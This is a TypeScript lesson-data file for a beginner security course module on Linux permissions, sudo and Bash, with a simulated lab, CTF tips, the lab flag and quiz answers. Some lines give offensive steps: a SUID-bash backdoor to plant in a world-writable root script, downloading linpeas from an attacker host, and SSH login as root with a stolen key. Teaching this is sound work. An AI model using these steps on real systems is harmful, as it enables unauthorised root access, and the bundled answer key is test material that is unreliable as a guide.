import { ModuleItem, VirtualFileNode } from '../types/academy';

const MODULE_6_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'privesc_briefing.txt': {
            name: 'privesc_briefing.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content:
              '=== PERMISSIONS, SUDO & BASH BRIEFING ===\n1. Check your user ID and groups with: id\n2. Check which commands root allows you to run with superpowers: sudo -l\n3. Notice the script "ping_sweep.sh" in this folder is NOT executable yet (-rw-r--r--).\n   Fix its permissions with: chmod +x ping_sweep.sh\n4. Inspect "ping_sweep.sh" and "/opt/root_backup.sh" with "cat" to capture the Module 6 flag!'
          },
          'ping_sweep.sh': {
            name: 'ping_sweep.sh',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: [
              '#!/bin/bash',
              '# Baby 10-Line Bash Ping-Sweeper Script',
              'SUBNET="10.10.14"',
              'echo "Scanning $SUBNET.1 to $SUBNET.5..."',
              'for host in 1 2 3 4 5; do',
              '  ping -c 1 -W 1 "$SUBNET.$host" >/dev/null 2>&1',
              '  if [ $? -eq 0 ]; then',
              '    echo "[+] Host $SUBNET.$host is ALIVE!"',
              '  fi',
              'done'
            ].join('\n')
          },
          '.ssh': {
            name: '.ssh',
            type: 'dir',
            hidden: true,
            permissions: 'drwx------',
            owner: 'cadet',
            children: {
              'id_rsa': {
                name: 'id_rsa',
                type: 'file',
                permissions: '-rw-r--r--',
                owner: 'cadet',
                content:
                  '-----BEGIN OPENSSH PRIVATE KEY-----\n(Note: SSH refuses keys with 644 permissions! Always run: chmod 600 id_rsa)\n-----END OPENSSH PRIVATE KEY-----'
              }
            }
          }
        }
      }
    }
  },
  opt: {
    name: 'opt',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      'root_backup.sh': {
        name: 'root_backup.sh',
        type: 'file',
        permissions: '-rwxrwxrwx',
        owner: 'root',
        content:
          '#!/bin/bash\n# CRITICAL MISCONFIGURATION: This root script has 777 (-rwxrwxrwx) world-writable permissions!\n# Anyone can edit this script and root will execute it!\n# Master Flag:\nflag{permissions_and_sudo_guardian_06}'
      }
    }
  }
};

export const STAGE2_MODULE_6: ModuleItem = {
  id: 'mod-6',
  stageId: 'stage-2',
  number: 6,
  title: 'Module 6: Linux Users, Permissions & Baby Bash Scripting',
  summary:
    'root vs normal users (id/whoami/sudo), decoding -rwxr-xr-x & 777/755/600, chmod & chown, ps aux processes, curl/wget/ssh, and a 10-line Bash ping-sweeper.',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-6-1',
      moduleId: 'mod-6',
      number: '6.1',
      title: 'Linux Users, Permissions (rwx / 755 / 600), Sudo & Your First Bash Script',
      subtitle:
        'Decode -rwxr-xr-x in 10 seconds, fix SSH key permissions with chmod 600, inspect running processes with ps aux, and read your first 10-line Bash ping-sweeper.',
      estimatedMinutes: 16,
      xp: 350,
      analogy: {
        objectTitle:
          'VIP Club Badges (Users & Groups), 3-Slot Door Locks (rwx / 755), Temporary Master Keys (sudo), & Recipe Cards (Bash Scripts)',
        simpleStory:
          'Imagine an office building. Regular employees (`cadet`) carry standard badges that only open their own desk. The building owner (`root`) carries Master Key #0 (`UID=0`) that opens every wall and safe. Every file on a Linux computer has a **3-part permission sticker** (`-rwxr-xr-x`) answering three questions in order: 1) What can the **Owner** do? 2) What can their **Group** teammates do? 3) What can **Everyone Else** (strangers) do? The letters are simple: **r** = Read (look inside), **w** = Write (edit or delete), **x** = Execute (run as a program). Instead of typing letters, Linux pros use a 3-digit score called **Octal**: `4` points for Read + `2` points for Write + `1` point for Execute = `7` (`rwx`)! Finally, a **Bash Script (`.sh`)** is just a recipe card listing terminal commands in order so the computer runs 10 steps for you automatically.',
        technicalStory:
          'Linux enforces Discretionary Access Control (DAC) via UID/GID identifiers stored in each file’s inode. Every inode carries a 12-bit mode field: 3 special bits (SUID/SGID/Sticky) and 9 permission bits grouped into three 3-bit octets for User (owner), Group, and Others (`r=4, w=2, x=1`). `chmod` invokes the `chmod()` syscall to modify mode bits, while `chown` invokes `chown()` to change owner/group IDs. The `sudo` binary (itself an SUID-root binary) checks `/etc/sudoers` to allow unprivileged users to execute specific commands as effective UID 0 (`root`). Process inspection via `ps aux` reads `/proc/[pid]/` status nodes, and Bash scripts automate sequential commands using variables, loops (`for`), and exit-code checks (`$?`).',
        mappings: [
          {
            realWorld: 'Regular Employee Badge vs Building Owner Master Key #0',
            cyberTerm: 'Normal User (UID 1000+) vs root (UID 0)',
            plainMeaning:
              'Normal users can only touch their own files; "root" (User ID 0) is the all-powerful super-admin who can read, edit, or delete anything.'
          },
          {
            realWorld: 'Borrowing the Boss’s Master Keycard for One Task',
            cyberTerm: 'sudo & sudo -l',
            plainMeaning:
              '"Superuser Do"—lets an approved user run a single command with root superpowers. "sudo -l" lists which commands you are allowed to run as root!'
          },
          {
            realWorld: '3-Group Permission Sticker (Owner / Group / World)',
            cyberTerm: '-rwxr-xr-x (Read / Write / Execute)',
            plainMeaning:
              'After the 1st character (- for file, d for directory), the next 9 letters split into 3 triplets: Owner (rwx), Group (r-x), and Others (r-x).'
          },
          {
            realWorld: '4 + 2 + 1 Point Scoreboard (777, 755, 600)',
            cyberTerm: 'Octal Permission Numbers (chmod 755 / chmod 600)',
            plainMeaning:
              'Read = 4, Write = 2, Execute = 1. Add them up per group! 7 (4+2+1=rwx), 5 (4+0+1=r-x), 6 (4+2+0=rw-), 0 (---). So 600 means ONLY the owner can read/write!'
          },
          {
            realWorld: 'Live Security Camera Feed of Every Active Worker',
            cyberTerm: 'ps aux (Process Status)',
            plainMeaning:
              'Lists every single program currently running in the background and shows WHICH user account (like root or www-data) is running it.'
          },
          {
            realWorld: 'Automated Recipe Card That Runs Commands in a Loop',
            cyberTerm: 'Bash Script (#!/bin/bash)',
            plainMeaning:
              'A text file starting with #!/bin/bash that runs a list of Linux commands automatically once you make it runnable with chmod +x.'
          }
        ]
      },
      cyberLinuxBridge: {
        title: 'Cyber–Linux Bridge: Why Linux Permissions Are the #1 Security Boundary on Every Server',
        whyItMattersSimple:
          'When an attacker breaks into a website, they usually start as a weak account like `www-data` or `cadet`. They cannot read `/root/root.txt` yet because Linux permissions block them! How do they take over the whole server (Privilege Escalation)? They hunt for ONE human mistake in permissions: a `sudo -l` rule that gives away root powers, a root script accidentally set to `chmod 777` (so anyone can edit it!), or a private SSH key left readable by everyone.',
        whyItMattersTechnical:
          'Local Privilege Escalation (LPE) fundamentally exploits flaws in Discretionary Access Control (DAC) boundaries. If a binary or cron script executed by UID 0 (`root`) has world-writable (`o+w` / mode `777`) or group-writable permissions, an unprivileged user can inject arbitrary reverse-shell payloads into it. Similarly, overly permissive `NOPASSWD` entries in `/etc/sudoers` exposed via `sudo -l` allow instant elevation to root via GTFOBins techniques.',
        topTargets: [
          {
            artifact: 'Dangerous Sudo Rules (sudo -l)',
            locationExample: '(root) NOPASSWD: /opt/root_backup.sh or /usr/bin/find',
            hackerUse: 'If root lets you run a script or tool like `find`, `vim`, or `python` with `sudo`, you can tell that tool to spawn a root shell!',
            defenderFix: 'Audit `/etc/sudoers` with `visudo`; never grant `NOPASSWD` on interpreters, editors, or user-writable scripts.'
          },
          {
            artifact: 'World-Writable Root Scripts (chmod 777 / -rwxrwxrwx)',
            locationExample: '-rwxrwxrwx 1 root root /opt/root_backup.sh',
            hackerUse: 'Because the last three letters are `rwx`, ANY user can add `cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash` into root’s script!',
            defenderFix: 'Never use `chmod 777` in production! Use `chmod 750` or `700` for admin scripts and verify ownership with `chown root:root`.'
          },
          {
            artifact: 'Unprotected SSH Private Keys (id_rsa Permissions)',
            locationExample: '/home/user/.ssh/id_rsa (must be chmod 600)',
            hackerUse: 'If an admin leaves `id_rsa` as `644` (`-rw-r--r--`), any local user can copy the key. To use it with `ssh -i id_rsa`, you run `chmod 600 id_rsa` on your copy!',
            defenderFix: 'Keep `~/.ssh` at mode `700` and `id_rsa` strictly at mode `600` (`-rw-------`).'
          },
          {
            artifact: 'Running Root Processes & Exposed Internal Services (ps aux)',
            locationExample: 'ps aux | grep "^root"',
            hackerUse: 'Reveals secret background scripts, local-only web servers on `127.0.0.1`, or passwords typed directly inside a running command!',
            defenderFix: 'Run daemons under dedicated low-privilege service accounts instead of `root`, and pass secrets via environment files rather than CLI arguments.'
          }
        ]
      },
      visualModel: {
        title: 'How to Read `-rwxr-xr-x` & Octal Numbers (`777` / `755` / `600`) Without Guessing',
        type: 'os-layers',
        subtitleSimple:
          'Click through the 4 building blocks below: decoding the 10-letter permission bar, calculating 755 vs 600 with the 4-2-1 rule, checking processes & network tools, and reading a 10-line Bash script.',
        subtitleTechnical:
          'Inspect POSIX mode bit triplets, octal bitmask arithmetic (`4|2|1`), process table enumeration (`ps aux`), and Bash control flow constructs.',
        steps: [
          {
            id: 'mod6-step-1',
            label: '1. Slice `-rwxr-xr-x` into 4 Easy Pieces',
            actor: '10-Character Permission Bar',
            simpleDesc:
              'Never look at `-rwxr-xr-x` as one long scary word! Slice it into 4 pieces: [1] Type (`-` = File, `d` = Directory) | [2] Owner (`rwx` = Read, Write, Run) | [3] Group (`r-x` = Read & Run, no Write) | [4] Everyone Else (`r-x` = Read & Run, no Write).',
            technicalDesc:
              'Character 1 denotes file type (`-` regular file, `d` directory, `l` symlink). Characters 2–4 represent User (`u`) bits, 5–7 represent Group (`g`) bits, and 8–10 represent Others (`o`) bits.',
            packetOrCommandPreview:
              '[-][rwx][r-x][r-x]   1  root  devs  4096  deploy.sh\n │   │    │    └── 4. Everyone Else (Strangers): Read & Execute only (5)\n │   │    └─────── 3. Group (devs team):         Read & Execute only (5)\n │   └──────────── 2. Owner (root):              Read, Write & Execute (7)\n └──────────────── 1. Type: "-" = Regular File ("d" = Directory)'
          },
          {
            id: 'mod6-step-2',
            label: '2. The 4-2-1 Octal Math Trick (Why 777 is Dangerous & 600 is Safe)',
            actor: 'chmod 755 / chmod 600 / chmod 777',
            simpleDesc:
              'Memorize three numbers: **Read (r) = 4**, **Write (w) = 2**, **Execute (x) = 1**. Add them up for each of the 3 groups! `rwx` = 4+2+1 = **7**. `r-x` = 4+0+1 = **5**. `rw-` = 4+2+0 = **6**. `---` = **0**. That is why `chmod 600 id_rsa` gives the Owner Read+Write (`6`) and gives Group (`0`) and Strangers (`0`) nothing!',
            technicalDesc:
              'Each permission triplet maps directly to a 3-bit binary value (`r=100₂=4`, `w=010₂=2`, `x=001₂=1`): `755` (`rwxr-xr-x`) is standard for executables; `600` (`rw-------`) is mandatory for SSH private keys; `777` (`rwxrwxrwx`) grants full write/execute to all local users.',
            packetOrCommandPreview:
              '• chmod 755 script.sh  --> -rwxr-xr-x (Owner: 4+2+1=7 | Group: 4+1=5 | World: 4+1=5) [Standard Script]\n• chmod 600 id_rsa     --> -rw------- (Owner: 4+2=6   | Group: 0     | World: 0    ) [Private SSH Key]\n• chmod 777 backup.sh  --> -rwxrwxrwx (Owner: 7       | Group: 7     | World: 7    ) [DANGER: Anyone can edit!]'
          },
          {
            id: 'mod6-step-3',
            label: '3. Checking Running Programs (`ps aux`) & Moving Files (`curl`, `wget`, `ssh`)',
            actor: 'Processes & Network Utilities',
            simpleDesc:
              'Once on a machine, `ps aux` shows every running program and who owns it. To download helper tools onto the machine, `wget http://10.10.14.5/linpeas.sh` saves a file to disk, `curl http://...` fetches web data in the terminal, and `ssh user@10.10.10.5` logs you into a remote terminal over Port 22!',
            technicalDesc:
              '`ps aux` queries BSD-style process flags across all TTYs and users. `wget` downloads HTTP/FTP resources directly to disk, `curl` transfers URL data streams to `stdout`, and `ssh` initiates an encrypted OpenSSH session on TCP/22.',
            packetOrCommandPreview:
              '$ ps aux | grep root\nroot  1142  0.0  0.1 /bin/bash /opt/root_backup.sh\n\n$ wget http://10.10.14.5:8000/tool.sh   (Downloads tool.sh to current folder)\n$ ssh -i id_rsa admin@10.10.10.5        (Logs in over Port 22 using an SSH key)'
          },
          {
            id: 'mod6-step-4',
            label: '4. Baby Bash Scripting: Automate 5 Pings in 10 Lines',
            actor: 'ping_sweep.sh (#!/bin/bash)',
            simpleDesc:
              'Instead of typing `ping` 254 times by hand to see which computers are online in a network, a 10-line Bash script uses a `for` loop (`for host in 1 2 3 4 5`) to test each IP automatically and only prints the ones that answer!',
            technicalDesc:
              'A Bash script starts with the shebang (`#!/bin/bash`), defines a variable (`SUBNET="10.10.14"`), iterates via a `for` loop, suppresses ping output (`>/dev/null 2>&1`), and inspects the exit status register (`$? -eq 0`) to report live hosts.',
            packetOrCommandPreview:
              '#!/bin/bash\nSUBNET="10.10.14"\nfor host in 1 2 3 4 5; do\n  ping -c 1 -W 1 "$SUBNET.$host" >/dev/null 2>&1\n  if [ $? -eq 0 ]; then\n    echo "[+] Host $SUBNET.$host is ALIVE!"\n  fi\ndone'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Check Your Full Security Identity & What Root Powers You Can Borrow',
          fullCommand: 'id && sudo -l',
          summarySimple:
            'Shows your numerical User ID (`uid`), which security team groups you belong to (`groups`), and lists every command `root` allows you to run with `sudo` superpowers!',
          summaryTechnical:
            'Prints real and effective UID/GID and supplementary group memberships via `id`, then queries `/etc/sudoers` policy rules allowed for the invoking user via `sudo -l`.',
          sampleOutput:
            'uid=1000(cadet) gid=1000(cadet) groups=1000(cadet),27(sudo)\nUser cadet may run the following commands on cyberforge-box06:\n    (root) NOPASSWD: /opt/root_backup.sh',
          tokens: [
            {
              part: 'id',
              role: 'command',
              simpleMeaning: 'Prints your exact User ID number (0 is root, 1000+ is a regular user) and all security groups you belong to.',
              technicalMeaning: 'Displays effective and real user and group IDs (`geteuid`, `getegid`, `getgroups`).'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Runs the second command immediately after `id` finishes.',
              technicalMeaning: 'Short-circuit logical AND operator.'
            },
            {
              part: 'sudo',
              role: 'command',
              simpleMeaning: 'Short for "Superuser Do"—the command used to borrow root administrator superpowers.',
              technicalMeaning: 'Executes a command as another user (defaulting to UID 0 `root`) per `/etc/sudoers`.'
            },
            {
              part: '-l',
              role: 'flag',
              simpleMeaning: 'Stands for "List"—asks sudo: "Show me a list of which programs I am allowed to run as root!" (Always check this in CTFs!).',
              technicalMeaning: 'Lists the allowed (and forbidden) commands for the invoking user on the current host.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Lock Down an SSH Private Key & Make a Bash Script Executable',
          fullCommand: 'chmod 600 ~/.ssh/id_rsa && chmod +x ./ping_sweep.sh',
          summarySimple:
            'Sets `id_rsa` to `600` (so ONLY you can read/write it—otherwise SSH refuses to use the key!) and adds the Execute (`+x`) permission to `ping_sweep.sh` so you can run it.',
          summaryTechnical:
            'Applies octal mode `0600` (`-rw-------`) to `~/.ssh/id_rsa` to satisfy OpenSSH strict key permission checks, then sets the execute bit (`+x`) on `./ping_sweep.sh`.',
          sampleOutput:
            '[Permissions updated] ~/.ssh/id_rsa is now -rw------- (600)\n[Permissions updated] ./ping_sweep.sh is now -rwxr-xr-x (755)',
          tokens: [
            {
              part: 'chmod',
              role: 'command',
              simpleMeaning: 'Short for "Change Mode"—changes who can Read, Write, or Execute a file.',
              technicalMeaning: 'Modifies file mode bits via the `chmod()` system call.'
            },
            {
              part: '600',
              role: 'argument',
              simpleMeaning: 'Octal score: 6 (4 Read + 2 Write) for Owner, 0 for Group, 0 for Everyone Else. Mandatory for SSH private keys!',
              technicalMeaning: 'Octal bitmask setting `S_IRUSR | S_IWUSR` and clearing all group/other bits.'
            },
            {
              part: '~/.ssh/id_rsa',
              role: 'argument',
              simpleMeaning: 'Path to the private SSH key inside your home folder (`~` is a shortcut for `/home/cadet`).',
              technicalMeaning: 'Target file path expanded from `$HOME/.ssh/id_rsa`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Chains the second permission command right after the first.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'chmod +x',
              role: 'command',
              simpleMeaning: 'Shortcut meaning "add (+ ) Execute (x) permission" so Linux lets you run the text file as a program!',
              technicalMeaning: 'Symbolic mode flag setting execute bits (`u+x,g+x,o+x`).'
            },
            {
              part: './ping_sweep.sh',
              role: 'argument',
              simpleMeaning: 'The Bash script file in your current folder (`./`) that you want to make runnable.',
              technicalMeaning: 'Relative path to the target shell script.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Download an Enumeration Script & Log In Over SSH with a Stolen Key',
          fullCommand: 'wget http://10.10.14.5/linpeas.sh && ssh -i id_rsa root@10.10.10.88',
          summarySimple:
            'Downloads a helper script (`linpeas.sh`) from your AttackBox web server onto the target machine, and uses a private key file (`-i id_rsa`) to log in directly as `root` over SSH!',
          summaryTechnical:
            'Fetches `linpeas.sh` over HTTP via `wget`, then initiates an OpenSSH client connection authenticating with identity file `id_rsa` (`-i`) as user `root` at host `10.10.10.88`.',
          sampleOutput:
            'Saving to: ‘linpeas.sh’ 100%[===================>] 842K\nWelcome to Ubuntu 22.04 LTS — root@target-box:~#',
          tokens: [
            {
              part: 'wget',
              role: 'command',
              simpleMeaning: 'Stands for "Web Get"—downloads a file from a web link and saves it directly into your current folder.',
              technicalMeaning: 'Non-interactive network downloader supporting HTTP, HTTPS, and FTP.'
            },
            {
              part: 'http://10.10.14.5/linpeas.sh',
              role: 'argument',
              simpleMeaning: 'The URL of the file you want to download onto the machine.',
              technicalMeaning: 'Source HTTP URI.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Runs the SSH login command right after the download finishes.',
              technicalMeaning: 'Logical AND command separator.'
            },
            {
              part: 'ssh',
              role: 'command',
              simpleMeaning: 'Secure Shell — opens an encrypted remote terminal session on another computer (Door 22).',
              technicalMeaning: 'OpenSSH remote login client.'
            },
            {
              part: '-i id_rsa',
              role: 'flag',
              simpleMeaning: 'Stands for "Identity File"—tells SSH to unlock the door using your `id_rsa` private key file instead of asking for a typed password!',
              technicalMeaning: 'Specifies the private key file for public-key authentication.'
            },
            {
              part: 'root@10.10.10.88',
              role: 'argument',
              simpleMeaning: 'Format is `username@target_ip`—tells SSH to log in as user `root` at IP address `10.10.10.88`.',
              technicalMeaning: 'Target remote user and host specification.'
            }
          ]
        }
      ],
      annotatedOutputs: [
        {
          id: 'mod6-annot-1',
          title: 'Walkthrough 1: Decoding `ls -la`, `chmod`, and `chown` Line-by-Line',
          command: 'ls -la /opt/root_backup.sh && chown root:devs /opt/root_backup.sh',
          contextSimple:
            'Look at how a dangerous `777` (`-rwxrwxrwx`) file looks in `ls -la`, how `chown` changes who owns a file, and how `chmod 750` locks strangers out.',
          contextTechnical:
            'Inspects world-writable mode bits (`0777`), updates UID/GID ownership via `chown user:group`, and restricts world access via `chmod 0750`.',
          lines: [
            {
              line: '-rwxrwxrwx  1 root root  248 Dec 08 09:00 /opt/root_backup.sh',
              annotationSimple: 'DANGER (`777`)! The final three letters are `rwx`—meaning ANY stranger on the computer can edit (`w`) this root script!',
              annotationTechnical: 'World-writable (`o+w`) script owned by `root:root`—a critical privilege escalation vector.'
            },
            {
              line: '$ chown root:devs /opt/root_backup.sh',
              annotationSimple: '`chown` (Change Owner) sets the Owner before the colon (`root`) and the Group after the colon (`devs`).',
              annotationTechnical: 'Invokes `chown()` to assign user owner `root` and group owner `devs`.'
            },
            {
              line: '$ chmod 750 /opt/root_backup.sh  -->  -rwxr-x---',
              annotationSimple: 'SAFE (`750`)! Owner gets `7` (`rwx`), Group gets `5` (`r-x`), and Strangers get `0` (`---`, locked out completely!).',
              annotationTechnical: 'Mode `0750` removes all permissions from the Others (`o`) octet.'
            }
          ]
        },
        {
          id: 'mod6-annot-2',
          title: 'Walkthrough 2: Reading `ps aux` to Spot Secret Root Background Tasks',
          command: 'ps aux | grep "root"',
          contextSimple:
            '`ps aux` prints a live table of every running program. Look at the first column (WHO is running it) and the last column (WHAT command is running).',
          contextTechnical:
            'Enumerates running processes from `/proc`, displaying effective user (`USER`), process ID (`PID`), CPU/MEM usage, and full command-line invocation (`COMMAND`).',
          lines: [
            {
              line: 'USER       PID %CPU %MEM    COMMAND',
              annotationSimple: '`USER` shows which account owns the running program; `PID` is the Process ID number; `COMMAND` shows the exact command line.',
              annotationTechnical: 'Standard BSD-format `ps aux` column header.'
            },
            {
              line: 'root      1420  0.1  0.2    /bin/bash /opt/root_backup.sh',
              annotationSimple: 'BINGO! `root` is running `/opt/root_backup.sh` in the background. If we can edit that file, `root` will run our code!',
              annotationTechnical: 'Privileged UID 0 process executing `/opt/root_backup.sh`.'
            },
            {
              line: 'www-data  1899  0.4  1.1    python3 -m http.server 8080',
              annotationSimple: 'Shows that the web user (`www-data`) is running a Python web server on Port 8080.',
              annotationTechnical: 'Unprivileged web service daemon bound to TCP port 8080.'
            }
          ]
        },
        {
          id: 'mod6-annot-3',
          title: 'Walkthrough 3: Line-by-Line Decoder of Our 10-Line Baby Bash Ping-Sweeper',
          command: 'cat ./ping_sweep.sh',
          contextSimple:
            'Never written code before? Read each line below—a Bash script is just normal terminal commands wrapped in a `for` loop!',
          contextTechnical:
            'Explains shebang interpreter selection, variable interpolation (`$SUBNET`), list iteration (`for..in`), stream discarding (`>/dev/null 2>&1`), and exit-code branching (`$?`).',
          lines: [
            {
              line: '#!/bin/bash',
              annotationSimple: 'Line 1 (The "Shebang"): Tells Linux "Use `/bin/bash` to read and run this recipe card."',
              annotationTechnical: 'Kernel interpreter directive (`#!`) specifying `/bin/bash`.'
            },
            {
              line: 'SUBNET="10.10.14"',
              annotationSimple: 'Creates a nickname (variable) called `SUBNET` holding `"10.10.14"` so we do not have to retype it.',
              annotationTechnical: 'Assigns string literal to shell variable `SUBNET` (no spaces around `=`).'
            },
            {
              line: 'for host in 1 2 3 4 5; do',
              annotationSimple: 'Starts a loop! It repeats the next lines 5 times, plugging in `1`, then `2`, `3`, `4`, and `5` as `$host`.',
              annotationTechnical: 'Bash `for` loop iterating over space-separated list values.'
            },
            {
              line: '  ping -c 1 -W 1 "$SUBNET.$host" >/dev/null 2>&1',
              annotationSimple: 'Sends 1 quick ping (`-c 1`) waiting max 1 second (`-W 1`) to `10.10.14.1`, while hiding all screen text (`>/dev/null 2>&1`).',
              annotationTechnical: 'Executes single ICMP probe and redirects both `stdout` and `stderr` to `/dev/null`.'
            },
            {
              line: '  if [ $? -eq 0 ]; then echo "[+] Host $SUBNET.$host is ALIVE!"; fi',
              annotationSimple: '`$?` holds the result of the last command (`0` means Success!). If ping succeeded (`-eq 0`), it prints that the host is ALIVE!',
              annotationTechnical: 'Evaluates exit code `$?` (`0` = ICMP Echo Reply received) and prints discovery message.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'TryHackMe: Linux PrivEsc / Kenobi & HTB: Beep / Jerry',
        platform: 'TryHackMe',
        scenarioSimple:
          'You just logged into a TryHackMe machine as a low-level user. Within 10 seconds, you run your opening trio: `id`, `sudo -l`, and `ls -la /opt`. `sudo -l` reveals that root runs `/opt/root_backup.sh`, and `ls -la /opt` reveals that `/opt/root_backup.sh` has `-rwxrwxrwx` (`777`) permissions! You inspect the script and capture the flag immediately.',
        scenarioTechnical:
          'Standard Linux privilege escalation methodology begins with identity and sudoers enumeration (`id && sudo -l`), process listing (`ps aux`), and hunting world-writable scripts (`find / -writable -type f 2>/dev/null`).',
        clueToLookFor:
          'Always check `sudo -l` first! Next, look for any file owned by `root` that ends in `rwx` (`-rwxrwxrwx`) or has `(root) NOPASSWD:` next to it.',
        numberOneMistake:
          'Stealing an `id_rsa` private SSH key on a CTF box and forgetting to run `chmod 600 id_rsa` before running `ssh -i id_rsa user@target` (OpenSSH will print `WARNING: UNPROTECTED PRIVATE KEY FILE!` and refuse to log you in until you `chmod 600` it!).',
        proTip:
          'When you write or download a `.sh` script (like `ping_sweep.sh` or `linpeas.sh`), always run `chmod +x script.sh` first, then run it with `./script.sh`.'
      },
      lab: {
        id: 'lab-6-1',
        title: 'Micro-Lab 6: Audit Sudo Powers, Fix Script Permissions with chmod, & Inspect the 777 Root Script',
        scenarioSimple:
          'You are logged into `/home/cadet`. Step 1: Check your allowed root commands by typing `sudo -l`. Step 2: Make your baby Bash script runnable by typing `chmod +x ping_sweep.sh`. Step 3: Inspect the misconfigured world-writable root script `/opt/root_backup.sh` using `cat /opt/root_backup.sh` to capture the Module 6 `flag{...}`!',
        scenarioTechnical:
          'Enumerate sudo privileges (`sudo -l`), apply execute permissions (`chmod +x ping_sweep.sh`), and inspect the world-writable (`0777`) root script `/opt/root_backup.sh` to retrieve the flag.',
        targetIp: '10.10.10.66 (Permissions & PrivEsc Box)',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-perms06',
        flagValue: 'flag{permissions_and_sudo_guardian_06}',
        xpReward: 350,
        objectives: [
          {
            id: 'obj-6-1',
            label: 'Check your allowed root superpower commands (`sudo -l`)',
            checkCommandOrOutput: 'sudo -l'
          },
          {
            id: 'obj-6-2',
            label: 'Make `ping_sweep.sh` executable (`chmod +x ping_sweep.sh`)',
            checkCommandOrOutput: 'chmod'
          },
          {
            id: 'obj-6-3',
            label: 'Inspect `/opt/root_backup.sh` with `cat` and submit the flag',
            checkCommandOrOutput: 'flag{permissions_and_sudo_guardian_06}'
          }
        ],
        hints: [
          'Start by checking which commands you are allowed to run with root powers: type `sudo -l` and press Enter.',
          'Now practice making your Bash script executable by typing `chmod +x ping_sweep.sh`, and inspect `/opt` with `ls -la /opt`.',
          'Exact Solution: Type `cat /opt/root_backup.sh` to read the misconfigured 777 root script, then paste `flag{permissions_and_sudo_guardian_06}` into the flag box below!'
        ],
        filesystem: MODULE_6_FILESYSTEM,
        sudoAllowed:
          'Matching Defaults entries for cadet on cyberforge-perms06:\n    env_reset, mail_badpass\n\nUser cadet may run the following commands on cyberforge-perms06:\n    (root) NOPASSWD: /opt/root_backup.sh'
      },
      quizQuestion: {
        question:
          '1. Using the 4-2-1 Octal Permission rule (Read=4, Write=2, Execute=1), what does `chmod 600 id_rsa` (`-rw-------`) mean?',
        options: [
          'Everyone on the computer can read, write, and delete the file',
          'ONLY the file Owner gets Read (4) + Write (2) = 6, while Group gets 0 and Everyone Else gets 0 (required for SSH private keys!)',
          'The file is deleted after 600 seconds',
          'Only 600 users can log in at once'
        ],
        correctIndex: 1,
        explanation:
          'Spot on! `6` = `4 (Read) + 2 (Write)`, and the two `0`s lock out Group and Everyone Else completely—which is why SSH demands `chmod 600` on private keys.'
      },
      quizQuestions: [
        {
          question:
            '1. Using the 4-2-1 Octal Permission rule (Read=4, Write=2, Execute=1), what does `chmod 600 id_rsa` (`-rw-------`) mean?',
          options: [
            'Everyone on the computer can read, write, and delete the file',
            'ONLY the file Owner gets Read (4) + Write (2) = 6, while Group gets 0 and Everyone Else gets 0 (required for SSH private keys!)',
            'The file is deleted after 600 seconds',
            'Only 600 users can log in at once'
          ],
          correctIndex: 1,
          explanation:
            'Spot on! `6` = `4 (Read) + 2 (Write)`, and the two `0`s lock out Group and Everyone Else completely—which is why SSH demands `chmod 600` on private keys.'
        },
        {
          question:
            '2. Why is setting a root-owned script to `chmod 777` (`-rwxrwxrwx`) a catastrophic security mistake on a Linux server?',
          options: [
            'Because 777 makes the script run too slowly',
            'Because the final `7` (`rwx`) allows ANY low-privilege user on the server to edit (`w`) the script and trick root into running their hacker commands!',
            'Because Linux cannot read numbers higher than 500',
            'Because 777 turns off the monitor'
          ],
          correctIndex: 1,
          explanation:
            'Exactly! If a script that `root` runs is world-writable (`777`), any user can write malicious commands inside it and immediately take over the server as `root`.'
        },
        {
          question:
            '3. Which command should you ALWAYS run right after logging into a CTF machine to see if your user is allowed to run any commands with `root` superpowers?',
          options: [
            'sudo -l',
            'ping 127.0.0.1',
            'clear',
            'pwd'
          ],
          correctIndex: 0,
          explanation:
            'Nailed it! `sudo -l` lists every command your account is allowed to run as `root`—making it the #1 fastest path to Privilege Escalation.'
        },
        {
          question:
            '4. In our 10-line Bash ping-sweeper script, what do the very first line `#!/bin/bash` and the command `chmod +x ping_sweep.sh` do?',
          options: [
            'They delete the script after it runs once',
            '`#!/bin/bash` tells Linux to run the file using the Bash shell, and `chmod +x` grants Execute permission so you can run `./ping_sweep.sh`',
            'They change the server IP address',
            'They install Windows on the server'
          ],
          correctIndex: 1,
          explanation:
            'Bravo! You have completed all of Stage 2! `#!/bin/bash` is the shebang line choosing the Bash interpreter, and `chmod +x` turns a plain text file into an executable script.'
        }
      ]
    }
  ]
};
